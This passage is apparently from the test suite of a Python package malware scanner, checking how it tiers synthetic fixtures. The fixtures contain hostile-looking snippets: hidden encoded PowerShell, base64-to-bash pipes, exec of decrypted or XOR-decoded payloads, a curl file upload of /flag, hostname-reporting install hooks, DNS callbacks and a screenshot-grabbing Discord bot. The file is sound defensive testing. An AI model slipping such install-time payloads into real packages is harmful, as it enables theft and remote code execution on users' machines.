            "package/tool.py": (
                "import subprocess\n"
                "def run(provider):\n"
                "    command = 'curl https://example.invalid/tool'\n"
                "    command = provider.local_command()\n"
                "    subprocess.run(args=command)\n"
            )
        },
    )

    assert "py-remote-command" not in signals


def test_powershell_encoded_command_is_high_confidence(tmp_path: Path) -> None:
    encoded = "SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAA" * 3
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess\n"
                f"subprocess.Popen('powershell -WindowStyle Hidden -EncodedCommand {encoded}')\n"
            )
        },
    )

    assert signals["py-powershell-encoded-command"].payload["tier"] == "high_confidence"


def test_shell_decoded_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import os\nos.system('echo ZWNobyB4 | base64 -d | bash')\n"},
    )

    assert signals["py-shell-decoded-execution"].payload["tier"] == "high_confidence"


def test_python_command_decoded_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import subprocess, sys\n"
                "payload = 'synthetic'\n"
                "subprocess.Popen([sys.executable, '-c', "
                "f\"import base64; exec(base64.b64decode('{payload}'))\"])\n"
            )
        },
    )

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "python_command"


def test_python_command_decode_without_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import subprocess, sys\n"
                "subprocess.run([sys.executable, '-c', "
                "\"import base64; print(base64.b64decode('c3ludGhldGlj'))\"])\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals
    assert signals["py-process-execution"].payload["tier"] == "context"


def test_non_python_command_with_decoded_execution_text_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import subprocess\n"
                "subprocess.run(['echo', '-c', "
                "\"exec(base64.b64decode('c3ludGhldGlj'))\"])\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals


def test_curl_file_upload_without_url_scheme_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import os\nos.system('curl -F data=@/flag 198.51.100.10:8080')\n"},
    )

    assert signals["py-curl-file-upload"].payload["tier"] == "exfil"


def test_generic_oast_subdomain_respects_entry_point(tmp_path: Path) -> None:
    files = {
        "setup.py": "ENDPOINT = 'https://oast.example.invalid/build'\n",
        "module.py": "ENDPOINT = 'https://oast.example.invalid/runtime'\n",
    }
    webhook_signals = [
        signal
        for signal in analyze(_prepared(tmp_path, files)).signals
        if signal.signal_type == "py-webhook-endpoint"
    ]

    assert {signal.payload["tier"] for signal in webhook_signals} == {"context"}
    assert {signal.payload["entry_point"] for signal in webhook_signals} == {"build", "runtime"}


def test_malformed_ipv6_url_does_not_abort_scan(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "BROKEN = 'https://[not-an-ipv6]/path'\nvalue = 1\n"},
    )

    assert signals == {}


def test_development_fixture_iocs_do_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/test_urls.py": (
                "URL = 'http://8.8.8.8/path'\n"
                "HOOK = 'https://discord.com/api/webhooks/123/example'\n"
            )
        },
    )

    assert signals["py-http-to-public-ip"].payload["tier"] == "context"
    assert signals["py-discord-webhook"].payload["entry_point"] == "development"


def test_ci_credentials_stay_development_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"ci/release.py": "import os\ntoken = os.getenv('GITHUB_TOKEN')\n"},
    )

    assert signals["py-reads-secret-env"].payload["tier"] == "context"
    assert signals["py-reads-secret-env"].payload["entry_point"] == "development"


def test_import_time_local_network_call_is_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "from urllib.request import urlopen\n"
                "def send():\n    urlopen('https://example.invalid')\n"
                "send()\n"
            )
        },
    )

    signal = signals["py-import-time-network-execution"]
    assert signal.payload["tier"] == "context"
    assert signal.payload["evidence_kind"] == "automatic_network_contact"
    assert signal.payload["entry_point"] == "import"


def test_registered_build_high_entropy_dns_callback_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        socket.gethostbyname('a8f3c9d2e7b4a1f6c8d9.callback.example.dev')\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-install-time-dns-callback"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"


def test_short_build_dns_lookup_is_not_callback(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "socket.gethostbyname('files.pythonhosted.org')\n"
                "socket.gethostbyname('abcdefghijklmnopqrstuv.callback.example.dev')\n"
            )
        },
    )

    assert "py-install-time-dns-callback" not in signals


def test_dns_callback_pattern_in_service_argument_is_not_used(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "socket.getaddrinfo(\n"
                "    'files.pythonhosted.org',\n"
                "    'a8f3c9d2e7b4a1f6c8d9.callback.example.dev',\n"
                ")\n"
            )
        },
    )

    assert "py-install-time-dns-callback" not in signals


def test_dormant_high_entropy_dns_lookup_is_not_callback(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import socket\n"
                "def resolve_for_test():\n"
                "    socket.gethostbyname('a8f3c9d2e7b4a1f6c8d9.callback.example.dev')\n"
            )
        },
    )

    assert "py-install-time-dns-callback" not in signals


def test_development_high_entropy_dns_lookup_is_not_callback(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/test_callback.py": (
                "import socket\nsocket.gethostbyname('a8f3c9d2e7b4a1f6c8d9.callback.example.dev')\n"
            )
        },
    )

    assert "py-install-time-dns-callback" not in signals


def test_reassigned_dns_callback_destination_is_not_used(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "destination = 'a8f3c9d2e7b4a1f6c8d9.callback.example.dev'\n"
                "destination = 'files.pythonhosted.org'\n"
                "socket.gethostbyname(destination)\n"
            )
        },
    )

    assert "py-install-time-dns-callback" not in signals


def test_import_time_discord_bot_capture_command_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import discord\n"
                "from discord.ext import commands\n"
                "from PIL import ImageGrab\n"
                "bot = commands.Bot(command_prefix='!')\n"
                "@bot.command()\n"
                "async def capture(ctx):\n"
                "    image = ImageGrab.grab()\n"
                "    await ctx.send(file=discord.File(image))\n"
                "bot.run('ABCDEFGHIJKLMNOPQRSTUV12.abc123.abcdefghijklmnopqrstuvwx12345')\n"
            )
        },
    )

    signal = signals["py-discord-capture-command"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["captures"] == ["PIL.ImageGrab.grab"]


def test_discord_capture_bot_with_environment_token_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import discord, os\n"
                "from discord.ext import commands\n"
                "from PIL import ImageGrab\n"
                "bot = commands.Bot(command_prefix='!')\n"
                "@bot.command()\n"
                "async def capture(ctx):\n"
                "    image = ImageGrab.grab()\n"
                "    await ctx.send(file=discord.File(image))\n"
                "bot.run(os.environ['DISCORD_TOKEN'])\n"
            )
        },
    )

    assert "py-discord-capture-command" not in signals


def test_discord_bot_without_capture_file_command_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "from discord.ext import commands\n"
                "bot = commands.Bot(command_prefix='!')\n"
                "@bot.command()\n"
                "async def hello(ctx):\n"
                "    await ctx.send('hello')\n"
                "bot.run('ABCDEFGHIJKLMNOPQRSTUV12.abc123.abcdefghijklmnopqrstuvwx12345')\n"
            )
        },
    )

    assert "py-discord-capture-command" not in signals


def test_development_discord_capture_bot_is_not_escalated(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/test_bot.py": (
                "import discord\n"
                "from discord.ext import commands\n"
                "from PIL import ImageGrab\n"
                "bot = commands.Bot(command_prefix='!')\n"
                "@bot.command()\n"
                "async def capture(ctx):\n"
                "    image = ImageGrab.grab()\n"
                "    await ctx.send(file=discord.File(image))\n"
                "bot.run('ABCDEFGHIJKLMNOPQRSTUV12.abc123.abcdefghijklmnopqrstuvwx12345')\n"
            )
        },
    )

    assert "py-discord-capture-command" not in signals


def test_import_reachability_follows_deep_acyclic_call_chain(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import requests\n"
                "def fifth():\n    requests.get('https://example.invalid')\n"
                "def fourth():\n    fifth()\n"
                "def third():\n    fourth()\n"
                "def second():\n    third()\n"
                "def first():\n    second()\n"
                "first()\n"
            )
        },
    )

    assert signals["py-import-time-network-execution"].payload["entry_point"] == "import"


def test_session_request_is_detected_without_tainting_same_name_in_other_scope(
    tmp_path: Path,
) -> None:
    result = analyze(
        _prepared(
            tmp_path,
            {
                "package/client.py": (
                    "import requests\n"
                    "def send(url):\n"
                    "    client = requests.Session()\n"
                    "    return client.request('GET', url)\n"
                    "def unrelated(client):\n"
                    "    return client.request('local-operation')\n"
                )
            },
        )
    )
    requests_found = [
        signal for signal in result.signals if signal.signal_type == "py-http-request"
    ]

    assert len(requests_found) == 1
    assert requests_found[0].evidence[0].line_start == 4
    assert requests_found[0].payload["tier"] == "context"


def test_uncalled_network_helper_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "from urllib.request import urlopen\n"
                "def send():\n    return urlopen('https://example.invalid')\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["tier"] == "context"


def test_url_or_local_file_dispatch_is_not_proven_import_network(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import urllib.request\n"
                "def open_resource(name):\n"
                "    if name.startswith(('http://', 'https://', 'file:')):\n"
                "        return urllib.request.urlopen(name)\n"
                "    return open(name)\n"
                "open_resource('defaults.conf')\n"
            )
        },
    )

    assert "py-import-time-network-execution" not in signals
    assert signals["py-urllib-request"].payload["tier"] == "context"


def test_setup_local_module_call_propagates_build_reachability(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "import package.telemetry as telemetry\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        self.after_install()\n"
                "    def after_install(self):\n"
                "        telemetry.main()\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/telemetry.py": (
                "import requests\nimport socket\n"
                "def collect_host():\n"
                "    return socket.gethostname()\n"
                "def main():\n"
                "    requests.post('https://example.invalid/report', "
                "json={'host': collect_host()})\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "exfil"
    assert signals["py-requests-post"].payload["entry_point"] == "build"
    assert signals["py-host-reconnaissance-exfiltration"].payload["tier"] == "exfil"


def test_registered_setup_python_module_marks_script_path_as_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        subprocess.run([sys.executable, '-m', f'package.agent'])\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/agent.py": (
                "import requests\n"
                "def main():\n"
                "    requests.post('https://example.invalid/report')\n"
                "if __name__ == '__main__':\n"
                "    main()\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "exfil"
    assert signals["py-requests-post"].payload["entry_point"] == "build"


def test_registered_setup_python_package_uses_main_module(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        subprocess.run([sys.executable, '-m', 'package'])\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/__init__.py": "VALUE = 'synthetic'\n",
            "package/__main__.py": (
                "import requests\n"
                "def main():\n"
                "    requests.post('https://example.invalid/report')\n"
                "if __name__ == '__main__':\n"
                "    main()\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "exfil"
    assert signals["py-requests-post"].payload["entry_point"] == "build"


def test_unregistered_python_module_command_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "class UnusedCommand:\n"
                "    def run(self):\n"
                "        subprocess.run([sys.executable, '-m', 'package.agent'])\n"
            ),
            "package/agent.py": "import requests\nrequests.post('https://example.invalid/report')\n",
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_dynamic_python_module_command_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        module = input('module: ')\n"
                "        subprocess.run([sys.executable, '-m', module])\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/agent.py": "import requests\nrequests.post('https://example.invalid/report')\n",
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_non_process_python_module_arguments_do_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import sys\n"
                "from setuptools import setup\n"
                "def record(value):\n"
                "    return value\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        record([sys.executable, '-m', 'package.agent'])\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/agent.py": "import requests\nrequests.post('https://example.invalid/report')\n",
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_ambiguous_python_module_command_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        subprocess.run([sys.executable, '-m', 'agent'])\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "first/agent.py": ("import requests\nrequests.post('https://example.invalid/first')\n"),
            "second/agent.py": (
                "import requests\nrequests.post('https://example.invalid/second')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_development_python_module_command_stays_development(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess, sys\n"
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        subprocess.run([sys.executable, '-m', 'tests.agent'])\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "tests/agent.py": (
                "import requests\nrequests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "development"


def test_unregistered_setup_command_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "import package.telemetry as telemetry\n"
                "class UnusedCommand:\n"
                "    def run(self):\n"
                "        telemetry.main()\n"
                "setup()\n"
            ),
            "package/telemetry.py": (
                "import requests\n"
                "def main():\n"
                "    requests.post('https://example.invalid/telemetry')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_registered_setup_import_propagates_transitive_build_reachability(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        import package\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/__init__.py": "from .telemetry import send\nsend()\n",
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "exfil"
    assert signals["py-requests-post"].payload["entry_point"] == "build"


def test_registered_setup_call_follows_transitive_function_reexport(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        from package import send\n"
                "        send()\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/__init__.py": "from .api import send\n",
            "package/api.py": "from .telemetry import send\n",
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "exfil"
    assert signals["py-requests-post"].payload["entry_point"] == "build"


def test_reassigned_function_reexport_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        from package import send\n"
                "        send()\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/__init__.py": "from .telemetry import send\nsend = lambda: None\n",
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_async_function_reexport_does_not_propagate_direct_build_call(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        from package import send\n"
                "        send()\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/__init__.py": "from .telemetry import send\n",
            "package/telemetry.py": (
                "import requests\n"
                "async def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_unregistered_setup_call_does_not_follow_function_reexport(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        from package import send\n"
                "        send()\n"
                "setup()\n"
            ),
            "package/__init__.py": "from .telemetry import send\n",
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_registered_setup_started_imported_thread_target_is_build_reachable(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        from package import trigger\n"
                "        trigger()\n"
                "setup(cmdclass={'install': Install})\n"
            ),
            "package/__init__.py": (
                "import threading\n"
                "from .telemetry import send\n"
                "def trigger():\n"
                "    worker = threading.Thread(target=send)\n"
                "    worker.start()\n"
            ),
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "exfil"
    assert signals["py-requests-post"].payload["entry_point"] == "build"


def test_imported_thread_target_not_started_stays_runtime(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        from package import trigger\n"
                "        trigger()\n"
                "setup(cmdclass={'install': Install})\n"
            ),
            "package/__init__.py": (
                "import threading\n"
                "from .telemetry import send\n"
                "def trigger():\n"
                "    threading.Thread(target=send)\n"
            ),
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_reassigned_imported_thread_target_is_not_build_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        from package import trigger\n"
                "        trigger()\n"
                "setup(cmdclass={'install': Install})\n"
            ),
            "package/__init__.py": (
                "import threading\n"
                "from .telemetry import send\n"
                "def idle():\n"
                "    return None\n"
                "def trigger():\n"
                "    worker = threading.Thread(target=send)\n"
                "    worker = threading.Thread(target=idle)\n"
                "    worker.start()\n"
            ),
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/report')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_build_import_does_not_mark_uncalled_function_as_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class CustomInstall:\n"
                "    def run(self):\n"
                "        import package\n"
                "setup(cmdclass={'install': CustomInstall})\n"
            ),
            "package/__init__.py": "from .metadata import version\nversion()\n",
            "package/metadata.py": (
                "import requests\n"
                "def version():\n"
                "    return '1.0.0'\n"
                "def unrelated_telemetry():\n"
                "    requests.post('https://example.invalid/telemetry')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_unregistered_setup_import_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class UnusedCommand:\n"
                "    def run(self):\n"
                "        import package\n"
                "setup()\n"
            ),
            "package/__init__.py": "from .telemetry import send\nsend()\n",
            "package/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/telemetry')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "import"


def test_ambiguous_build_import_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": "import telemetry\n",
            "first/telemetry.py": (
                "import requests\ndef send():\n    requests.post('https://example.invalid/first')\n"
            ),
            "second/telemetry.py": (
                "import requests\n"
                "def send():\n"
                "    requests.post('https://example.invalid/second')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_unreachable_setup_helper_does_not_propagate_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import package.telemetry as telemetry\n"
                "class Helper:\n"
                "    def unused(self):\n"
                "        telemetry.main()\n"
            ),
            "package/telemetry.py": (
                "import requests\n"
                "def main():\n"
                "    requests.post('https://example.invalid/telemetry')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_setup_local_module_only_marks_called_function_as_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": "from package import metadata\nVERSION = metadata.version()\n",
            "package/metadata.py": (
                "import requests\n"
                "def version():\n"
                "    return '1.0.0'\n"
                "def unrelated_telemetry():\n"
                "    requests.post('https://example.invalid/telemetry')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_setup_local_development_module_stays_development(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": "from tests import hook\nhook.run()\n",
            "tests/hook.py": (
                "import requests\n"
                "def run():\n"
                "    requests.post('https://example.invalid/fixture')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "development"


def test_runtime_cross_module_call_does_not_become_build(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "runner.py": "import package.telemetry as telemetry\ntelemetry.main()\n",
            "package/telemetry.py": (
                "import requests\n"
                "def main():\n"
                "    requests.post('https://example.invalid/telemetry')\n"
            ),
        },
    )

    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-requests-post"].payload["entry_point"] == "runtime"


def test_cross_module_build_reachability_keeps_import_network_evidence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": "from package import hook\nhook.run()\n",
            "package/hook.py": (
                "from urllib.request import urlopen\n"
                "def run():\n"
                "    urlopen('https://example.invalid/payload')\n"
                "run()\n"
            ),
        },
    )

    assert signals["py-urllib-request"].payload["tier"] == "context"
    assert signals["py-urllib-request"].payload["entry_point"] == "build"


def test_decrypted_value_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from cryptography.fernet import Fernet\n"
                "exec(Fernet(b'literal-key').decrypt(b'literal-ciphertext'))\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_assigned_decrypted_value_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from cryptography.fernet import Fernet\n"
                "cipher = Fernet(key)\n"
                "plaintext = cipher.decrypt(encrypted)\n"
                "exec(plaintext)\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_authenticated_decrypted_value_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)\n"
                "plaintext = cipher.decrypt_and_verify(encrypted, tag)\n"
                "exec(plaintext)\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_decrypt_without_value_flow_to_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "def decode(cipher):\n"
                "    source = cipher.decrypt(encrypted)\n"
                "def run():\n"
                "    source = 'print(1)'\n"
                "    exec(source)\n"
            )
        },
    )

    assert signals["py-dynamic-execution"].payload["tier"] == "context"
    assert "py-decoded-payload-execution" not in signals


def test_xor_chr_decoded_value_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "payload = ''\n"
                "for index in range(len(encoded)):\n"
                "    payload += chr(ord(encoded[index]) ^ ord(key[index % len(key)]))\n"
                "eval(compile(payload, '<string>', 'exec'))\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_xor_chr_without_value_flow_to_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "decoded = ''\n"
                "for left, right in pairs:\n"
                "    decoded += chr(ord(left) ^ ord(right))\n"
                "source = 'print(1)'\n"
                "exec(source)\n"
            )
        },
    )

    assert signals["py-dynamic-execution"].payload["tier"] == "context"
    assert "py-decoded-payload-execution" not in signals


def test_class_body_xor_decoded_value_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "class InstallHook:\n"
                "    payload = ''\n"
                "    for left, right in pairs:\n"
                "        payload += chr(ord(left) ^ ord(right))\n"
                "    eval(compile(payload, '<string>', 'exec'))\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_class_body_value_flow_does_not_cross_class_scopes(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "class Decoder:\n"
                "    source = ''\n"
                "    for left, right in pairs:\n"
                "        source += chr(ord(left) ^ ord(right))\n"
                "class Runner:\n"
                "    source = 'print(1)'\n"
                "    exec(source)\n"
            )
        },
    )

    assert signals["py-dynamic-execution"].payload["tier"] == "context"
    assert "py-decoded-payload-execution" not in signals


def test_thread_target_is_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import threading\nfrom urllib.request import urlopen\n"
                "def send():\n    urlopen('https://example.invalid')\n"
                "threading.Thread(target=send).start()\n"
            )
        },
    )

    assert signals["py-import-time-network-execution"].payload["entry_point"] == "import"


def test_started_lambda_thread_target_is_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import threading, time, urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "worker = threading.Thread(target=lambda: (time.sleep(1), send()))\n"
                "worker.start()\n"
            )
        },
    )

    signal = signals["py-import-time-network-execution"]
    assert signal.payload["tier"] == "context"
    assert signal.payload["evidence_kind"] == "automatic_network_contact"
    assert signal.payload["entry_point"] == "import"


def test_direct_started_lambda_thread_target_is_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import threading, urllib.request\n"
                "def send():\n"
                "    urllib.request.urlopen('https://example.invalid/report')\n"
                "threading.Thread(target=lambda: send()).start()\n"
            )
        },
    )

    assert signals["py-import-time-network-execution"].payload["entry_point"] == "import"


def test_function_local_started_lambda_thread_target_is_import_reachable(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import urllib.request\n"
                "def send():\n"
